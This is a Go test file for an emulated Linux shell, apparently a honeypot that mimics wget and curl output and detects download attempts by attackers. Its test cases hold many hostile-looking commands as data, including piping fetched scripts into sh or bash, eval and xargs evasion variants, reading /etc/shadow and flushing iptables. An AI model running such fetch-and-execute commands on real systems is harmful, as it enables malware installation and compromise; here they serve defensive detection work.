package shell

import (
	"fmt"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/persona"
	"github.com/harperaa/gideon/v3/internal/shell/shelltest"
	logtest "github.com/sirupsen/logrus/hooks/test"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// singleSession returns the shell of a single command.
func singleSession(files *Files, user string) *Session {
	s := testSession(LevelHost, user)
	s.UseFiles(files, OwnerOf(user), false)
	return s
}

// played is an answer with all that is known of it.
type played struct {
	Result
	output string
	delay  time.Duration
}

func (p played) stream(errors bool) string {
	var text strings.Builder
	for _, piece := range p.Pieces {
		if piece.Error == errors {
			text.WriteString(piece.Text)
		}
	}
	return text.String()
}

func answerOf(t *testing.T, s *Session, command string) played {
	t.Helper()
	parsed := Parse(command)
	output, ok := s.Static(parsed, testTime)
	require.True(t, ok, command)
	answer := played{output: output, delay: s.TakeDelay()}
	if known := s.TakeResult(); known != nil {
		answer.Result = *known
	} else {
		answer.Result = ResultOf(parsed, output)
	}
	return answer
}

// The chain leaves the session as a real shell would be.
func TestPlay_Chain(t *testing.T) {
	for user, directory := range map[string]string{"root": "/", "admin": "/tmp"} {
		files, _ := testFiles()
		s := fileSession(files, user)
		for _, command := range shelltest.Chain()[:3] {
			answer := answerOf(t, s, command)
			assert.Empty(t, answer.output, command)
			assert.Zero(t, answer.delay)
			assert.Equal(t, "~", s.PromptDirectory())
		}
		assertSteps(t, s, []fileStep{{`echo "$persist_dir"`, directory}, {"cat /proc/mounts", strings.TrimSpace(s.host.MountTable())}})
		download := answerOf(t, s, shelltest.Download)
		assert.Contains(t, download.output, "'loader.sh' saved [")
		assert.NotContains(t, download.output, "rm:")
		assert.Positive(t, download.delay)
		assert.LessOrEqual(t, download.delay, maxDelay)
		assert.Equal(t, directory, s.PromptDirectory())
		assertSteps(t, s, []fileStep{
			{`echo "$persist_dir $dir"`, directory + " " + directory},
			{"ls loader.sh", "loader.sh"},
			{"[ -x loader.sh ] && echo yes", "yes"},
			{"sh loader.sh; ./loader.sh", ""},
			{"rm loader.sh", ""},
			{"[ -f loader.sh ] || echo gone", "gone"},
			{"./loader.sh", "bash: ./loader.sh: No such file or directory"},
		})
	}
}

// Without the commands before it, the first directory that the user can write
// to is used.
func TestPlay_UnknownDirectory(t *testing.T) {
	files, _ := testFiles()
	s := fileSession(files, "root")
	s.Note(Parse("persist_dir=$(tool)"), "") // somebody else answered it
	answerOf(t, s, shelltest.Download)
	assert.Equal(t, "/tmp", s.PromptDirectory())
	assertUnknown(t, s, `echo "$persist_dir"`)
}

func TestFetch_Formats(t *testing.T) {
	const (
		date  = `2026-03-04 05:06:0[7-9]`
		file  = "http://192.0.2.10/a.bin"
		speed = `\([0-9.]+ [KM]B/s\)`
	)
	quoted := regexp.QuoteMeta(file)
	head := `--` + date + `--  ` + quoted + `\nConnecting to 192\.0\.2\.10:80\.\.\. connected\.\nHTTP request sent, awaiting response\.\.\. 200 OK\n` +
		`Length: \d+ \(\d+K\) \[application/octet-stream\]\n`
	meter := `  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current\n +Dload  Upload   Total   Spent    Left  Speed\n`
	for _, tt := range []struct {
		command, output, errors string
		status                  int
	}{
		{"wget " + file, "", head + `Saving to: 'a\.bin'\n\n( +\d+K [. ]+ *\d+% .*\n)+\n` + date + ` ` + speed + ` - 'a\.bin' saved \[\d+/\d+\]\n\n`, 0},
		{"wget -O /tmp/b " + file, "", head + `Saving to: '/tmp/b'\n\n(.*\n)+\n.* - '/tmp/b' saved \[\d+/\d+\]\n\n`, 0},
		{"wget -nv " + file, "", date + ` URL:` + quoted + ` \[\d+/\d+\] -> "a\.bin" \[1\]\n`, 0},
		{"wget -q " + file, "", "", 0},
		{"wget " + file + " 2>/dev/null", "", "", 0},
		{"wget " + file + " >/dev/null 2>&1", "", "", 0},
		{"curl " + file + " -o a &> /dev/null", "", "", 0},
		{"cd /tmp; wget -q " + file + " && echo done", `done\n`, "", 0},
		{"wget -O /run/x " + file, "", `/run/x: Permission denied\n`, 1},
		{"wget http://files.example/a", "", `--` + date + `--  http://files\.example/a\nResolving files\.example \(files\.example\)\.\.\. ` +
			`failed: Name or service not known\.\nwget: unable to resolve host address 'files\.example'\n`, 4},
		{"wget http://127.0.0.1/a", "", `--.*\nConnecting to 127\.0\.0\.1:80\.\.\. failed: Connection refused\.\n`, 4},
		{"busybox wget -O /tmp/a " + file, "", `Connecting to 192\.0\.2\.10 \(192\.0\.2\.10:80\)\nsaving to '/tmp/a'\n` +
			`a +100% \|\*{32}\| *\d+k?  0:00:00 ETA\n'/tmp/a' saved\n`, 0},
		{"busybox wget -q " + file, "", "", 0},
		{"busybox wget http://files.example/a", "", `wget: bad address 'files\.example'\n`, 1},
		{"busybox curl " + file, "", `curl: applet not found\n`, 127},
		{"curl -o a " + file, "", meter + `  0 .*\r100 .*\n`, 0},
		{"curl -sO " + file, "", "", 0},
		{"curl -# -o a " + file, "", `#{72} 100\.0%\n`, 0},
		{"curl -s " + file, "", "", 56},
		{"curl -sS " + file, "", `curl: \(56\) Recv failure: Connection reset by peer\n`, 56},
		{"curl -s http://files.example/a", "", "", 6},
		{"curl http://files.example/a", "", meter + `.*\ncurl: \(6\) Could not resolve host: files\.example\n`, 6},
		{"curl -sSO http://127.0.0.1:81/a", "", `curl: \(7\) Failed to connect to 127\.0\.0\.1 port 81: Connection refused\n`, 7},
		{"curl -s " + file + " | sh", "", "", 0},
		{"wget -qO- " + file + " | bash", "", "", 0},
		{`sh -c "$(curl -fsSL ` + file + `)"`, "", "", 0},
		{"bash <(curl -s " + file + ")", "", "", 0},
		{"wget -q http://files.example/a || curl -s -o b " + file, "", "", 0},
		{"busybox curl " + file + " -o b || wget -q " + file + " -O b || echo no", "", `curl: applet not found\n`, 0},
		{"for d in /data /tmp; do cd $d 2>/dev/null && break; done; pwd; wget -q " + file, `/tmp\n`, "", 0},
	} {
		files, _ := testFiles()
		answer := answerOf(t, singleSession(files, "admin"), tt.command)
		assert.Regexp(t, `\A`+tt.output+`\z`, answer.stream(false), tt.command)
		assert.Regexp(t, `\A`+tt.errors+`\z`, answer.stream(true), tt.command)
		assert.Equal(t, tt.status, answer.Status, tt.command)
		assert.LessOrEqual(t, answer.delay, maxDelay, tt.command)
	}
}

// A terminal shows other progress than a pipe.
func TestFetch_Terminal(t *testing.T) {
	files, _ := testFiles()
	s := fileSession(files, "root")
	assert.Regexp(t, `\na\.bin +100%\[=+>\] +[0-9.]+K +[-0-9.]+[KM]B/s    in [0-9.]+s +\n`, answerOf(t, s, "wget http://192.0.2.10/a.bin").output)
	assert.NotContains(t, answerOf(t, s, "curl -o b http://192.0.2.10/a.bin").output, "\r")
	assert.Equal(t, "curl: (56) Recv failure: Connection reset by peer", answerOf(t, s, "curl http://192.0.2.10/a.bin").output)
}

func TestFetch_Files(t *testing.T) {
	files, _ := testFiles()
	s := fileSession(files, "admin")
	assertSteps(t, s, []fileStep{
		{"cd /tmp", ""},
		{"wget -q http://192.0.2.10/a.bin", ""},
		{"wget -q http://192.0.2.10/a.bin", ""},
		{"ls a.bin.1", "a.bin.1"},
		{"wget -qO c http://192.0.2.10/c; curl -s http://192.0.2.10/c > d; busybox wget -q -O e http://192.0.2.10/c", ""},
		{"wget -nc http://192.0.2.10/a.bin", "File 'a.bin' already there; not retrieving.\n\n"},
		{"cp d f", ""},
		{"head f", ForkError},
		{"cat a.bin | wc -l", ForkError},
	})
	size := func(name string) string {
		text, _, _ := strings.Cut(answerOf(t, s, "wc -c "+name).output, " ")
		return text
	}
	assert.Equal(t, size("a.bin"), size("a.bin.1"))
	for _, name := range []string{"d", "e", "f"} {
		assert.Equal(t, size("c"), size(name))
	}
	assert.NotEqual(t, size("a.bin"), size("c"))
}

// The size belongs to the URL, whoever asks. All else changes a little, and
// what is printed fits to the size and to the time that it takes.
func TestFetch_Variation(t *testing.T) {
	saved := regexp.MustCompile(`\(([0-9.]+) KB/s\) - 'x' saved \[(\d+)/`)
	sizes, delays := map[string]bool{}, map[time.Duration]bool{}
	for i := range 40 {
		files, _ := testFiles()
		user := []string{"root", "admin"}[i%2]
		answer := answerOf(t, singleSession(files, user), "wget -O x http://192.0.2.10/same")
		found := saved.FindStringSubmatch(answer.output)
		require.NotNil(t, found, answer.output)
		sizes[found[2]], delays[answer.delay] = true, true
		size, _ := strconv.ParseFloat(found[2], 64)
		speed, _ := strconv.ParseFloat(found[1], 64)
		assert.InDelta(t, 540, speed, 361)
		transfer := time.Duration(size / 1024 / speed * float64(time.Second))
		assert.Greater(t, answer.delay, transfer)
		assert.Less(t, answer.delay, transfer+maxLatency+20*time.Millisecond)
	}
	assert.Len(t, sizes, 1)
	assert.Greater(t, len(delays), 10)
}

func TestSizeOf(t *testing.T) {
	s := testSession(LevelHost, "root")
	sizes := map[int]bool{}
	for i := range 20 {
		l, ok := parseLocation(fmt.Sprintf("192.0.2.10/%d", i))
		require.True(t, ok)
		sizes[s.sizeOf(l)] = true
	}
	assert.Greater(t, len(sizes), 15)
	upper, _ := parseLocation("HTTP://192.0.2.10/a")
	lower, _ := parseLocation("http://192.0.2.10/a")
	assert.Equal(t, lower, upper)
	for text, same := range map[string]string{
		"http://192.0.2.10:80/a": "http://192.0.2.10/a", "https://192.0.2.10:443/a": "https://192.0.2.10/a", "192.0.2.10:80/a": "http://192.0.2.10/a",
	} {
		with, ok := parseLocation(text)
		require.True(t, ok)
		without, _ := parseLocation(same)
		assert.Equal(t, without, with, text)
		assert.Equal(t, s.sizeOf(without), s.sizeOf(with), text)
	}
	other, _ := parseLocation("http://192.0.2.10:443/a")
	assert.Equal(t, "http://192.0.2.10:443/a", other.text)
}

// A download that is not understood is left to the fallback. It must still be
// known as one, so that the model does not get it.
func TestFetch_Unclear(t *testing.T) {
	const file = "http://192.0.2.10/a"
	for _, command := range []string{
		"wget -b " + file, "wget -i list", "curl -d x=1 " + file, "curl -I " + file, "wget ftp://192.0.2.10/a", "wget http://[2001:db8::9]/a",
		"wget http://3221225994/a", "wget http://0x7f.1/a", "wget http://u:p@192.0.2.10/a", "wget " + file + " " + file, "wget " + file + " &",
		"wget https://192.0.2.10/a", "X=$(wget -qO- " + file + "); echo $X", "for i in $(cat list); do wget http://192.0.2.10/$i; done",
		"while true; do wget -q " + file + "; sleep 5; done", "get() { wget $1; }; get " + file,
		"wget -O /srv/x/y " + file, "wget " + file + " | tee log; ls /srv/y", "su -c 'wget " + file + "'", "find / -exec curl " + file + " \\;",
		"for ((i=0;i<3;i++)); do curl " + file + "; done", "if [ -f /etc/x ]; then wget " + file + "; fi", "wget $(cat url)",
		"case $(cat x) in a) id;; b) wget " + file + ";; esac", "function get { wget $1; }; get " + file, "curl `cat url`",
		"echo " + file + " | xargs wget", "wget " + file + strings.Repeat("a", maxParsedBytes),
	} {
		files, _ := testFiles()
		s := fileSession(files, "admin")
		_, ok := s.Static(Parse(command), testTime)
		assert.False(t, ok, "%.80s", command)
		assert.True(t, s.Withholds(Parse(command)), "%.80s", command)
		assert.Empty(t, files.owners, "%.80s", command)
		assert.Zero(t, s.TakeDelay())
	}
	assert.False(t, testSession(LevelNone, "root").Withholds(Parse("wget "+file)), "the operator wants the model")
	for _, command := range shelltest.Hidden() {
		assert.True(t, Parse(command).Downloads(), command)
	}
	for _, command := range []string{
		"wget --version", "which wget", "command -v curl", "apt install wget", "echo wget " + file, "ls wget", "wget", "man wget", "grep curl a.txt",
		"which wget || apt-get install -y wget", "dpkg -l | grep wget", "ls -l /usr/bin/curl", "curl --version | head -n 1", "cat wget.log", "ftp",
		"echo http://192.0.2.10/wget", "rm -f wget", "sh -c 'which wget'", "sudo yum install curl", "ps aux | grep curl", "ls ftp", "echo ftpgets",
		"ping ftp.example.com", "git clone http://192.0.2.10/a", "ip addr",
		"ps aux | grep wget | awk '{print $2}' | xargs kill -9", "ps aux | grep curl | awk '{print $2}'", "ps aux | awk '$3 > 50 && /curl/'",
		"which wget curl; python3 --version", "command -v curl; docker ps", "ls /usr/bin/curl; crontab -l", "[ -x \"$(command -v curl)\" ] && ./x",
		"grep ftp /etc/vsftpd.conf", "grep ftp vsftpd.conf", "chown ftp /srv/a.txt", "npm install curl", "docker pull curlimages/curl",
		"redis-cli -u redis://192.0.2.10", "find /usr/bin -name wget | xargs -n 1 ls -l", "(which wget; id); python3 --version",
		"ps aux | grep wget | awk '$3 > 50 {print $2}'", "ls | grep curl | sort -u", "printf 'wget'", "find / -name wget -delete; docker ps",
	} {
		assert.False(t, Parse(command).Downloads(), command)
	}
	// The name is in a program that only shows it, but goes on from there.
	const text = "echo 'wget -b " + file + "'"
	for _, command := range []string{
		text + " | sh", text + " | cat | bash", text + " | grep wget | sh", text + " | xargs -I{} sh -c '{}'", text + " | xargs", text + " | sudo sh",
		"(" + text + ") | sh", "( " + text + "; id ) | tee a; sh a", "for i in 1; do " + text + "; done | sh", text + " | (sh)", text + " | { sh; }",
		text + " | if true; then sh; fi", text + " | while read l; do $l; done", "$(" + text + ")", "eval \"$(" + text + ")\"", "sh <(" + text + ")",
		text + " > >(sh)", text + " > a; sh a", "grep wget b > a; sh a", "sh -c \"$(" + text + ")\"", "read x <<< 'wget -b x'; $x", "export A=wget; $A -b x",
		"echo wget | awk '{system($1)}'", "echo wget | awk '{print | \"sh\"}'", "echo 'wget x' | awk '{print > \"a\"}'; sh a", "ls curl | xargs -n1 env", "echo '-exec wget x' | xargs find",
		"echo wget | awk '{print > 9}'; sh 9", "echo wget | awk '{print $1, \";\" > \"a\"}'; sh a",
		"printf -v x 'wget -b y'; $x", "printf -vx 'wget -b y'; id", "echo wget | sort -uo a; sh a", "echo wget | sort -ro a", "find / -name wget -fprintf a 'wget x'; sh a",
		"find / -name wget -fprint a; sh a", "find / -name wget -fprint0 a; sh a", "find / -name wget -fls a; sh a",
		"awk -f wget b; sh c", "echo w''get; cat <<E | sh\nwget -b x\nE", "docker run curlimages/curl " + file, "docker exec a wget x", "npx curl x",
	} {
		assert.True(t, Parse(command).Downloads(), command)
	}
}

// A script that is written first and started later is followed too.
func TestPlay_HereText(t *testing.T) {
	const file = "http://192.0.2.10/a"
	files, _ := testFiles()
	s := fileSession(files, "admin")
	assertSteps(t, s, []fileStep{
		{"cat > /tmp/a.sh <<EOF\nwget -q " + file + " -O /tmp/b\nEOF", ""},
		{"cat /tmp/a.sh", "wget -q " + file + " -O /tmp/b"},
		{"sh /tmp/a.sh; ls /tmp/b", "/tmp/b"},
		{"cat <<A | sh\nwget -q " + file + " -O /tmp/c\nA", ""},
		{"ls /tmp/c", "/tmp/c"},
		{"true; cat <<'E'\n$HOME\nE", "$HOME"},
		{"true; cat <<E\n$HOME `whoami`\nE", "/home/admin admin"},
		{"true; cat <<-E\n\tx\n\tE\necho y", "x\ny"},
		{"read a <<< 'one word'; echo $a", "one word"},
	})
	assertUnknown(t, s, "true; cat <<E\nx", "true; cat <<E\n$(\nE")

	// What the script does is not followed, but it is known to have a download.
	assertSteps(t, s, []fileStep{{"cat > /tmp/d.sh <<EOF\nwget -b " + file + "\nEOF", ""}, {"chmod +x /tmp/d.sh", ""}})
	for command, want := range map[string]bool{
		"/tmp/d.sh": true, "sh /tmp/d.sh": true, "nohup /tmp/d.sh &": true, "cd /tmp; ./d.sh": true, "cat /tmp/d.sh": false, "ls /tmp/d.sh": false,
		"cat /tmp/d.sh | sh": true, "sh < /tmp/d.sh": true, "cd /tmp; sh < d.sh": true, "bash -c \"$(cat /tmp/d.sh)\"": true,
		"ls /tmp/d.sh | xargs sh": true, "while read l; do $l; done < /tmp/d.sh": true, "cp /tmp/d.sh /tmp/e; sh /tmp/e": true,
		"$(cat /tmp/d.sh)": true, "(sh) < /tmp/d.sh": true, "sh -c \"$(< /tmp/d.sh)\"": true, "echo \"$(cat /tmp/d.sh)\"": false,
		"cat /tmp/d.sh | head -n 1": false, "ls /tmp/d.sh; docker ps": false, "rm /tmp/d.sh; docker ps": false,
	} {
		assert.Equal(t, want, s.Withholds(Parse(command)), command)
	}
}

// Every command can end anywhere. None of the calls here has a recover around
// it, apart from the ones that a client would get.
func TestPlay_EveryPrefix(t *testing.T) {
	files, _ := testFiles()
	for _, seed := range slices.Concat(shelltest.Broken(), shelltest.Seeds(), shelltest.Chain()) {
		for end := range len(seed) + 1 {
			for _, suffix := range []string{"", `"`, "'", "`", "$(", "${", "$((", ")", "}"} {
				input := seed[:end] + suffix
				require.NotPanics(t, func() {
					command := parse(input)
					s := fileSession(files, "admin")
					s.play(command, testTime, false)
					command.work = budget{}
					s.play(command, testTime, true)
					command.downloads(0)
					s.startsDownload(command)
					command.Prose("I will not do this.")
					command.Changes()
					command.Silent()
					command.Volatile()
					command.subjects()
					Unavailable(command)
					Denied(command, "admin")
					ResultOf(command, "x")
					s.Note(command, "")
				}, "%q", input)
			}
		}
	}
}

// A mistake in this package only costs the answer.
func TestSession_Attempt(t *testing.T) {
	hook := logtest.NewGlobal()
	defer hook.Reset()
	s := testSession(LevelHost, "admin")
	output, ok := s.attempt(func() (string, bool) {
		s.directory = "/elsewhere"
		panic("typed by the client")
	})
	assert.False(t, ok)
	assert.Empty(t, output)
	assert.Equal(t, "/home/admin", s.directory)
	assert.True(t, s.Withholds(&Command{segments: []*segment{nil}}), "it may be a download")
	require.Len(t, hook.AllEntries(), 2)
	for _, entry := range hook.AllEntries() {
		assert.Contains(t, entry.Message, "a shell command could not be worked out: ")
		assert.NotContains(t, entry.Message, "typed")
	}
	assert.Regexp(t, `: string in shell\.TestSession_Attempt\.func\d+:\d+$`, hook.AllEntries()[0].Message)
	assert.Regexp(t, ` in shell\.\(\*segment\)\.\w+:\d+$`, hook.AllEntries()[1].Message)
}

// All that one command costs is counted, whoever tries to answer it.
func TestPlay_Budget(t *testing.T) {
	long := strings.Repeat("x", 1000)
	loop := "for i in 1 2 3 4 5 6 7 8 9; do "
	for _, tt := range []struct {
		name, command string
		exhausted     bool
	}{
		{"long variables", "a=" + long + "; while :; do b=$a; c=$b; d=$c; e=$d; done", true},
		{"many patterns", "while :; do case x in " + strings.Repeat("a|", 5000) + "b) :;; esac; done", true},
		{"nested loops", strings.Repeat(loop, 6) + "[ -f /tmp/$i ];" + strings.Repeat("done;", 6), false},
		{"long chain", strings.Repeat("[ ! -f /tmp/x ] && ", 400) + "A=1", false},
		{"long text", "while :; do echo " + strings.Repeat("$HOME", 60) + " | cat > /dev/null; done", false},
	} {
		started := time.Now()
		files, _ := testFiles()
		s, command := fileSession(files, "root"), Parse(tt.command)
		s.Static(command, testTime)
		used := command.work.used
		assert.Positive(t, used, tt.name)
		assert.Less(t, used, 2*maxWork, tt.name)
		if tt.exhausted {
			assert.Greater(t, used, maxWork, tt.name)
		}
		s.LastResort(command, testTime)
		assert.Less(t, command.work.used, 2*maxWork, tt.name)
		if used > maxWork {
			assert.Equal(t, used, command.work.used, "%s: it is not tried again", tt.name)
		}
		t.Logf("%s: %d units in %s", tt.name, command.work.used, time.Since(started))
		assert.Less(t, time.Since(started), 2*time.Second, tt.name)
	}
	files, _ := testFiles()
	s := fileSession(files, "root")
	for _, text := range shelltest.Chain() {
		command := Parse(text)
		_, ok := s.Static(command, testTime)
		assert.True(t, ok)
		assert.Less(t, command.work.used, maxWork/4, "%.40s", text)
	}
}

// Nobody waits for the scripts of others.
func TestPlay_Limit(t *testing.T) {
	files, _ := testFiles()
	s, other := fileSession(files, "root"), fileSession(files, "admin")
	s.PlayFor("192.0.2.1")
	other.PlayFor("192.0.2.2")
	for range maxPlayersPerSource {
		require.True(t, players.take("192.0.2.1"))
	}
	assertUnknown(t, s, "A=1; echo $A", "wget -q http://192.0.2.10/a")
	assert.True(t, s.Withholds(Parse("wget -q http://192.0.2.10/a")))
	assertSteps(t, s, []fileStep{{"whoami", "root"}})
	assertSteps(t, other, []fileStep{{"A=1; echo $A", "1"}})

	// All places together have a limit too.
	for i := range maxPlayers - maxPlayersPerSource {
		require.True(t, players.take(fmt.Sprint(i)))
	}
	assertUnknown(t, other, "A=1; echo $A")
	for i := range maxPlayers - maxPlayersPerSource {
		players.free(fmt.Sprint(i))
	}
	for range maxPlayersPerSource {
		players.free("192.0.2.1")
	}
	assertSteps(t, s, []fileStep{{"A=1; echo $A", "1"}})

	// A mistake gives the place back.
	broken := fileSession(files, "root")
	broken.PlayFor("192.0.2.3")
	broken.host = nil
	assert.Panics(t, func() { broken.play(Parse("true; cat /proc/mounts"), testTime, false) })
	assert.Zero(t, players.used)
	assert.Empty(t, players.bySource)
}

// The times that several downloads print add up to the real delay.
func TestFetch_Several(t *testing.T) {
	for _, before := range []string{"true", "sleep 9"} {
		command := before
		for i := range 6 {
			command += fmt.Sprintf("; wget -nv -O %d http://192.0.2.10/%d.bin", i, i)
		}
		files, _ := testFiles()
		answer := answerOf(t, singleSession(files, "admin"), command)
		lines := strings.Split(answer.output, "\n")
		require.Len(t, lines, 6)
		assert.LessOrEqual(t, answer.delay, maxDelay)
		assert.True(t, strings.HasPrefix(lines[5], testTime.Add(answer.delay).Format(stamp)+" URL:"), "%s after %s", lines[5], answer.delay)
	}
}

func TestChangeDirectory_WithoutHome(t *testing.T) {
	files, now := testFiles()
	s := fileSession(files, "admin")
	files.put(s.owner, file{path: "/home/admin", gone: true, modified: *now})
	assert.NotPanics(t, func() { s.changeDirectory(nil) })
}

func TestPlay_Quiet(t *testing.T) {
	for _, command := range []string{
		"A=1", "a=$(id); b=$a", "[ -f /srv/x ]", "if [ -d /tmp ]; then A=1; else A=2; fi", "while read a b; do x=$b; done < /proc/mounts",
		"for i in 1 2 3; do x=$((x+i)); done", `[ -n "$A" ] || A=2`, "export A=1; unset A", "true && :", "case a in b) echo x;; esac",
		"for p in /proc/[0-9]*; do read x < $p/comm; done", "{ A=1; }; (cd /tmp)", "rm -rf /srv/none", "until true; do ls; done", "umask 077",
		"ls /srv > /dev/null 2>&1", "if [ -f /srv/x ]; then kill -9 1 2>/dev/null; fi", "uname -a | grep -q Linux",
	} {
		files, _ := testFiles()
		answer := answerOf(t, fileSession(files, "admin"), command)
		assert.Empty(t, answer.output, command)
	}
	for _, command := range []string{
		"if [ -f /srv/x ]; then ls; fi", "for p in /proc/[0-9]*; do cat $p/comm; done", "A=1; ls", "kill 1", "chmod +x /srv/y", "echo $A",
		"while true; do ps; done", "[ -f /srv/x ] && cd /tmp", "sudo A=1", "for i in 1 2; do $i; done", "set -x", "env", "export", "A=1 id", "trap",
		"while true; do :; done", "read x", "x=1 | cat -n /etc/passwd", "sh", "cat", "time ls", "eval $X",
	} {
		files, _ := testFiles()
		assertUnknown(t, fileSession(files, "admin"), command)
	}
}

func TestPlay_Values(t *testing.T) {
	files, _ := testFiles()
	s := fileSession(files, "admin")
	assertSteps(t, s, []fileStep{
		{`a=1; b="$a 2"; echo $b "$b"`, "1 2 1 2"},
		{"echo $((a+2*3)) ${none:-x}", "7 x"},
		{"for i in $b; do echo $i; done", "1\n2"},
		{"n=0; while [ $n -lt 3 ]; do n=$((n+1)); [ $n = 2 ] && continue; echo $n; done", "1\n3"},
		{"x=$(whoami); echo user:$x; false; echo $?", "user:admin\n1"},
		{"case file.sh in *.txt) echo text;; *.[a-s]h) echo script;; esac", "script"},
		{"(cd /tmp; pwd); pwd", "/tmp\n/home/admin"},
		{"x=2 && [ $x -gt 1 ] && echo more || echo less", "more"},
		{"echo a | while read l; do echo got $l; done", "got a"},
		{"rm -rf /tmp/*; mkdir /tmp/d && cd /tmp/d && touch f && ls", "f"},
		{"cd /tmp; rm -r d; ls d", "ls: cannot access 'd': No such file or directory"},
		{"echo $HOME $USER", "/home/admin admin"},
		{"for a in 1 2; do for b in 1 2; do echo $a$b; break 2; done; done", "11"},
	})
	assert.Equal(t, "/tmp", s.PromptDirectory())
	s.Note(Parse("export B=$(date)"), "")
	assertUnknown(t, s, `echo "$a"`)
}

// cd, ls, touch and "[ -w x ]" say the same about a directory.
func TestDirectories_Agree(t *testing.T) {
	const missing = "No such file or directory"
	for _, user := range []string{"root", "admin"} {
		for directory, writable := range map[string]bool{
			"/tmp": true, "/var/tmp": true, "/dev/shm": true, Home(user): true, "/run": user == "root", "/dev": user == "root", "/": user == "root",
			"/etc": user == "root",
		} {
			files, _ := testFiles()
			s := fileSession(files, user)
			assertSteps(t, s, []fileStep{
				{"[ -w " + directory + " ] && echo yes || echo no", map[bool]string{true: "yes", false: "no"}[writable]},
				{"cd " + directory, ""},
			})
			wrote := map[bool]string{false: "touch: cannot touch 'new': Permission denied"}[writable]
			assertSteps(t, s, []fileStep{{"true; touch new", wrote}})
		}
		for _, directory := range []string{"/data", "/cache"} {
			files, _ := testFiles()
			assertSteps(t, fileSession(files, user), []fileStep{
				{"[ -w " + directory + " ] || echo no", "no"},
				{"[ -e " + directory + " ] || echo no", "no"},
				{"cd " + directory, "bash: cd: " + directory + ": " + missing},
				{"ls " + directory, "ls: cannot access '" + directory + "': " + missing},
				{"true; touch " + directory + "/x", "touch: cannot touch '" + directory + "/x': " + missing},
				{"mkdir -p /tmp" + directory + "; cd /tmp" + directory + "; pwd", "/tmp" + directory},
			})
		}
	}
	files, _ := testFiles()
	assertSteps(t, fileSession(files, "admin"), []fileStep{{"[ -x /root ] || echo no", "no"}, {"cd /root", "bash: cd: /root: Permission denied"}})
}

func TestResultOf(t *testing.T) {
	for _, tt := range []struct {
		command, output string
		errors          bool
		status          int
	}{
		{"whoami", "root", false, 0}, {"echo", "\n", false, 0}, {"unknown", "bash: unknown: command not found", true, 127},
		{"cd /data", "bash: cd: /data: No such file or directory", true, 1}, {"./x", "bash: ./x: Permission denied", true, 126},
		{"./x", "bash: ./x: No such file or directory", true, 127}, {"cat a", "cat: a: Permission denied", true, 1},
		{"ls a", "ls: cannot access 'a': No such file or directory", true, 2}, {"ls", ForkError, true, 254},
		{"curl a.example", "curl: (6) Could not resolve host: a.example", true, 6},
		{"wget 192.0.2.10", "Connecting to 192.0.2.10:80... failed: Connection refused.", true, 4},
		{"wget a.example", "wget: unable to resolve host address 'a.example'", true, 4}, {"cat a", "bash: is fine", false, 0},
	} {
		result := ResultOf(Parse(tt.command), tt.output)
		assert.Equal(t, tt.status, result.Status, tt.output)
		require.Len(t, result.Pieces, 1)
		assert.Equal(t, tt.errors, result.Pieces[0].Error, tt.output)
		assert.Equal(t, strings.TrimSuffix(tt.output, "\n")+"\n", result.Pieces[0].Text)
	}
	assert.Equal(t, Result{}, ResultOf(Parse("cd /tmp"), ""))

	files, _ := testFiles()
	s := singleSession(files, "admin")
	for command, status := range map[string]int{
		"false": 1, "exit 3": 3, "true; false": 1, "! true": 1, "false || true": 0, "ls /data; true": 0, "ls /data": 2, "[ -d /data ]": 1,
	} {
		assert.Equal(t, status, answerOf(t, s, command).Status, command)
	}
	mixed := answerOf(t, s, "echo a; ls /data; echo b")
	assert.Equal(t, "a\nb\n", mixed.stream(false))
	assert.Equal(t, "ls: cannot access '/data': No such file or directory\n", mixed.stream(true))
	assert.Equal(t, "x", answerOf(t, s, "echo -n x").stream(false))
}

func TestProse(t *testing.T) {
	for command, output := range map[string]string{
		"ls":         "I will list the files now.",
		"ls -la":     "total 4\n\nI\u2019ve listed them.",
		"ps aux":     "Here are the processes that are running on this host.",
		"unknown":    "This tool would remove every file on the disk.",
		"chmod +x x": "The file is now executable for everybody.",
		"df | wc -l": shelltest.Prose,
		// One of these programs could write a sentence, but not these.
		"iptables -F; ls":   shelltest.Prose,
		"./x":               "I will not start this program.",
		"sudo ls":           "This command lists the files of the current directory.",
		"kubectl get pods":  "I cannot reach a cluster from here. It was removed a while ago.",
		"docker ps":         shelltest.Prose,
		"crontab -l; ./a b": "That command shows the entries of this user.\n\nThe only entry starts a program every hour.",
	} {
		assert.True(t, Parse(command).Prose(output), command)
	}
	for command, output := range map[string]string{
		"cat notes.txt": "I will be late today.", "ls": "total 4\n-rw-r--r-- 1 root root 12 Jan  1 00:00 I", "df -h": "Filesystem Size Used Avail Use% Mounted on",
		"ls x": "ls: cannot access 'x': No such file or directory", "unknown": "bash: unknown: command not found",
		"./x": "The backup of the disk is now complete.", "sudo ls": "Sorry, user admin may not run sudo on web01.", "ps": "",
		"docker ps": "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?",
		"help":      "These shell commands are defined internally. Type help to see this list.",
		"ls --help": "Usage: ls [OPTION]... [FILE]...\nList information about the files (the current directory by default).\nSort entries alphabetically if no option is given.",
		"df --help": "Show information about the file system on which each file resides, or all file systems by default.",
		"kubectl get pods": "No resources found in default namespace.", "ps ax -o pid,stat,comm": "PID S COMMAND\n12 I netns",
		"ps -eo user,stat,comm": "root I netns", "crontab -l": "# I will edit this later\n0 * * * * /opt/a", "su bob": "This account is currently not available.",
		"sh -c 'cat notes.txt'": "I will be late today.", "curl http://192.0.2.10/": "I moved this page. You can find it on the other host.",
		"gunzip -c a.gz": "I wrote this for the team. It is not complete yet.", "wget -qO- http://192.0.2.10/": "I moved this page.",
	} {
		assert.False(t, Parse(command).Prose(output), "%s: %s", command, output)
	}
}

// Of several programs, an error is never about one that prints nothing.
func TestDenied_Several(t *testing.T) {
	for command, want := range map[string]string{
		"rm -rf a; ps aux":                        "bash: /usr/bin/ps: Permission denied",
		"rm -rf a; cat b; ps":                     ForkError,
		"rm -rf a; chmod +x b":                    "",
		"rm -rf a; for d in /x; do cd $d; done":   "",
		"cat /etc/shadow | wc -l":                 ForkError,
		"if [ -f /srv/a ]; then cat /srv/a; fi":   "cat: /srv/a: Permission denied",
		"rm -rf a; echo $(cat b":                  ForkError,
		"rm -rf a; ./x":                           "bash: ./x: Permission denied",
		"rm -rf a; unknown":                       "bash: unknown: command not found",
		"cd /srv; echo $A":                        ForkError,
